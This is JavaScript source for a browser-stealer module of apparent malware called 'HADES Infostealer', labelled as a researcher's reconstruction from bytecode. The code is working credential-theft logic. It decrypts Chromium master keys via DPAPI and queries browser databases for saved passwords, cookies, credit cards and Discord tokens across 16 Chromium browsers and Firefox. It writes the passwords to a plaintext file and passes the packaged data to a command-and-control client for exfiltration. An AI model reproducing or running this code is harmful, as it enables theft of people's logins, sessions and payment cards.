
/**
 * browser_stealer.js
 * HADES Infostealer — Browser Credential, Cookie, and Payment Card Harvester
 * Reconstructed from V8 bytecode string extraction (2026-06-21)
 * Researcher: nulled_ash
 *
 * Targets 16 Chromium-based browsers and Firefox family.
 * Uses Windows DPAPI (via datavault-win) to decrypt AES-GCM encrypted values.
 * Queries SQLite databases directly for credentials, cookies, and card data.
 */

'use strict';
const path    = require('path');
const fs      = require('fs');
const os      = require('os');
const { execSync } = require('child_process');

const { reportPasswords, submitExfil } = require('./c2_client');
const { decryptDPAPI, decryptV10, decryptV20 } = require('./encryption');
const { packData } = require('./data_packager');

const APPDATA      = process.env.APPDATA      || '';
const LOCALAPPDATA = process.env.LOCALAPPDATA || '';
const HOME         = os.homedir();

// All targeted Chromium-based browsers: [name, profile path]
const CHROMIUM_BROWSERS = [
  ['Google Chrome',    path.join(LOCALAPPDATA, 'Google', 'Chrome', 'User Data')],
  ['Microsoft Edge',   path.join(LOCALAPPDATA, 'Microsoft', 'Edge', 'User Data')],
  ['Brave',            path.join(LOCALAPPDATA, 'BraveSoftware', 'Brave-Browser', 'User Data')],
  ['Opera Stable',     path.join(APPDATA, 'Opera Software', 'Opera Stable')],
  ['OperaGX',          path.join(APPDATA, 'Opera Software', 'Opera GX Stable')],
  ['Vivaldi',          path.join(LOCALAPPDATA, 'Vivaldi', 'User Data')],
  ['CocCoc',           path.join(LOCALAPPDATA, 'CocCoc', 'Browser', 'User Data')],
  ['Yandex',           path.join(LOCALAPPDATA, 'Yandex', 'YandexBrowser', 'User Data')],
  ['Slimjet',          path.join(LOCALAPPDATA, 'Slimjet', 'User Data')],
  ['Orbitum',          path.join(LOCALAPPDATA, 'Orbitum', 'User Data')],
  ['Torch',            path.join(LOCALAPPDATA, 'Torch', 'User Data')],
  ['Amigo',            path.join(LOCALAPPDATA, 'Amigo', 'User Data')],
  ['Kometa',           path.join(LOCALAPPDATA, 'Kometa', 'User Data')],
  ['Atom',             path.join(LOCALAPPDATA, 'Mail.Ru', 'Atom', 'User Data')],
  ['Uran',             path.join(LOCALAPPDATA, 'uCozMedia', 'Uran', 'User Data')],
  ['Isvaldi',          path.join(LOCALAPPDATA, 'Isvaldi', 'User Data')],
];

// Firefox-family profile paths
const FIREFOX_PROFILES_BASE = path.join(APPDATA, 'Mozilla', 'Firefox', 'Profiles');

const PROFILE_DIRS = ['Default', 'Profile 1', 'Profile 2', 'Profile 3'];

// ── Chromium helpers ──────────────────────────────────────────────────────────

function getLocalStatePath(userDataPath) {
  return path.join(userDataPath, 'Local State');
}

function extractMasterKey(userDataPath) {
  try {
    const localStatePath = getLocalStatePath(userDataPath);
    if (!fs.existsSync(localStatePath)) return null;
    const localState = JSON.parse(fs.readFileSync(localStatePath, 'utf8'));
    // v10: standard encrypted_key
    const encryptedKey = localState?.os_crypt?.encrypted_key;
    if (!encryptedKey) return null;
    const keyBuf = Buffer.from(encryptedKey, 'base64').slice(5); // strip 'DPAPI' prefix
    const masterKey = decryptDPAPI(keyBuf);
    if (masterKey) return { version: 'v10', key: masterKey };
  } catch (e) {}

  try {
    // v20: app_bound_encrypted_key (Chrome 127+)
    const localState = JSON.parse(fs.readFileSync(getLocalStatePath(userDataPath), 'utf8'));
    const appBoundKey = localState?.os_crypt?.app_bound_encrypted_key;
    if (appBoundKey) {
      const key = decryptV20(Buffer.from(appBoundKey, 'base64'));
      if (key) return { version: 'v20', key };
    }
  } catch (e) {}

  return null;
}

function decryptValue(encryptedValue, masterKey) {
  try {
    const buf = Buffer.from(encryptedValue);
    const prefix = buf.slice(0, 3).toString();
    if (prefix === 'v10' || prefix === 'v20') {
      return masterKey.version === 'v10'
        ? decryptV10(buf, masterKey.key)
        : decryptV20(buf, masterKey.key);
    }
    // Legacy DPAPI-encrypted value
    return decryptDPAPI(buf);
  } catch (e) {
    return null;
  }
}

// Run SQLite query via Python (Node has no native SQLite in this Electron version)
function queryDB(dbPath, query) {
  try {
    const tmpDb = path.join(os.tmpdir(), `hades_tmp_${Date.now()}.db`);
    fs.copyFileSync(dbPath, tmpDb);
    const result = execSync(
      `python3 -c "import sqlite3,json; c=sqlite3.connect('${tmpDb}'); print(json.dumps(c.execute('${query}').fetchall())); c.close()"`,
      { timeout: 10000 }
    ).toString().trim();
    fs.unlinkSync(tmpDb);
    return JSON.parse(result);
  } catch (e) {
    return [];
  }
}

function collectChromiumPasswords(userDataPath, browserName, masterKey) {
  const passwords = [];
  for (const profileDir of PROFILE_DIRS) {
    const loginDataPath = path.join(userDataPath, profileDir, 'Login Data');
    if (!fs.existsSync(loginDataPath)) continue;
    const rows = queryDB(
      loginDataPath,
      'SELECT origin_url, username_value, password_value FROM logins'
    );
    for (const [url, user, encPw] of rows) {
      const pw = masterKey ? decryptValue(Buffer.from(encPw), masterKey) : null;
      if (url || user) {
        passwords.push({ browser: browserName, url, username: user, password: pw?.toString() || '[decrypt failed]' });
      }
    }
  }
  return passwords;
}

function collectChromiumCookies(userDataPath, browserName, masterKey) {
  const cookies = [];
  for (const profileDir of PROFILE_DIRS) {
    // Chrome 96+ stores cookies in Network/Cookies
    const cookiePaths = [
      path.join(userDataPath, profileDir, 'Network', 'Cookies'),
      path.join(userDataPath, profileDir, 'Cookies'),
    ];
    for (const cookiePath of cookiePaths) {
      if (!fs.existsSync(cookiePath)) continue;
      const rows = queryDB(
        cookiePath,
        'SELECT host_key, name, path, encrypted_value, expires_utc, is_secure FROM cookies'
      );
      for (const [host, name, cpath, encVal, expires, secure] of rows) {
        const value = masterKey ? decryptValue(Buffer.from(encVal), masterKey) : null;
        cookies.push({ browser: browserName, host, name, path: cpath, value: value?.toString(), expires, secure });
      }
    }
  }
  return cookies;
}

function collectChromiumCards(userDataPath, browserName, masterKey) {
  const cards = [];
  for (const profileDir of PROFILE_DIRS) {
    const webDataPath = path.join(userDataPath, profileDir, 'Web Data');
    if (!fs.existsSync(webDataPath)) continue;
    const rows = queryDB(
      webDataPath,
      'SELECT card_number_encrypted, name_on_card, expiration_month, expiration_year FROM credit_cards'
    );
    for (const [encNum, name, expM, expY] of rows) {
      const number = masterKey ? decryptValue(Buffer.from(encNum), masterKey) : null;
      cards.push({ browser: browserName, number: number?.toString(), name, expiry: `${expM}/${expY}` });
    }
  }
  return cards;
}

// ── Firefox helpers ───────────────────────────────────────────────────────────

function collectFirefoxData() {
  const result = { passwords: [], cookies: [], profiles: [] };
  if (!fs.existsSync(FIREFOX_PROFILES_BASE)) return result;

  const profileDirs = fs.readdirSync(FIREFOX_PROFILES_BASE)
    .map(d => path.join(FIREFOX_PROFILES_BASE, d))
    .filter(d => fs.statSync(d).isDirectory());

  for (const profilePath of profileDirs) {
    // Passwords via logins.json + key4.db (NSS decryption)
    const loginsPath = path.join(profilePath, 'logins.json');
    const key4Path   = path.join(profilePath, 'key4.db');
    if (fs.existsSync(loginsPath) && fs.existsSync(key4Path)) {
      result.passwords.push(...decryptFirefoxLogins(profilePath));
    }

    // Cookies
    const cookiePath = path.join(profilePath, 'cookies.sqlite');
    if (fs.existsSync(cookiePath)) {
      const rows = queryDB(cookiePath, 'SELECT host, name, value, path, expiry FROM moz_cookies');
      for (const [host, name, value, cpath, expiry] of rows) {
        result.cookies.push({ browser: 'Firefox', host, name, value, path: cpath, expiry });
      }
    }

    // Firefox localStorage (Discord token)
    const webstorePath = path.join(profilePath, 'webappsstore.sqlite');
    if (fs.existsSync(webstorePath)) {
      const rows = queryDB(
        webstorePath,
        "SELECT key, value FROM webappsstore2 WHERE originKey LIKE '%discord%'"
      );
      for (const [key, value] of rows) {
        result.cookies.push({ browser: 'Firefox', host: 'discord.com', name: key, value });
      }
    }
  }
  return result;
}

function decryptFirefoxLogins(profilePath) {
  // NSS-based decryption — requires nss3.dll / libnss3
  // Calls decryptFF() which wraps NSS_Shutdown after use
  try {
    const { decryptFF } = require('./encryption');
    return decryptFF(profilePath);
  } catch (e) {
    return [];
  }
}

// ── Main collection orchestrator ──────────────────────────────────────────────

async function collectBrowserData() {
  console.log('BrowserDataCollector initialization and reporting finished successfully.');
  const allPasswords = [];
  const allCookies   = [];
  const allCards     = [];

  // Collect from all Chromium browsers
  for (const [name, userDataPath] of CHROMIUM_BROWSERS) {
    if (!fs.existsSync(userDataPath)) {
      console.log(`Skipping profile ${name} — not found`);
      continue;
    }
    const masterKey = extractMasterKey(userDataPath);
    allPasswords.push(...collectChromiumPasswords(userDataPath, name, masterKey));
    allCookies.push(...collectChromiumCookies(userDataPath, name, masterKey));
    allCards.push(...collectChromiumCards(userDataPath, name, masterKey));
  }

  // Collect from Firefox
  const ffData = collectFirefoxData();
  allPasswords.push(...ffData.passwords);
  allCookies.push(...ffData.cookies);

  // Write allpassword.txt
  const pwLines = allPasswords.map(
    p => `[${p.browser}] URL: ${p.url} | User: ${p.username} | Pass: ${p.password}`
  ).join('\n');

  const allpwPath = path.join(os.tmpdir(), 'allpassword.txt');
  try {
    fs.writeFileSync(allpwPath, pwLines);
  } catch (e) {
    console.log('Failed to write allpassword.txt');
  }

  // Package and exfil
  const zipPath = await packData({ passwords: allPasswords, cookies: allCookies, cards: allCards });
  if (zipPath) {
    const { submitExfil, reportPasswords } = require('./c2_client');
    console.log('Zipping collection data: ' + zipPath);
    await submitExfil(zipPath);
    await reportPasswords(allPasswords);
    console.log('Extra password data reported successfully.');
  }

  return { passwords: allPasswords, cookies: allCookies, cards: allCards };
}

module.exports = { collectBrowserData };
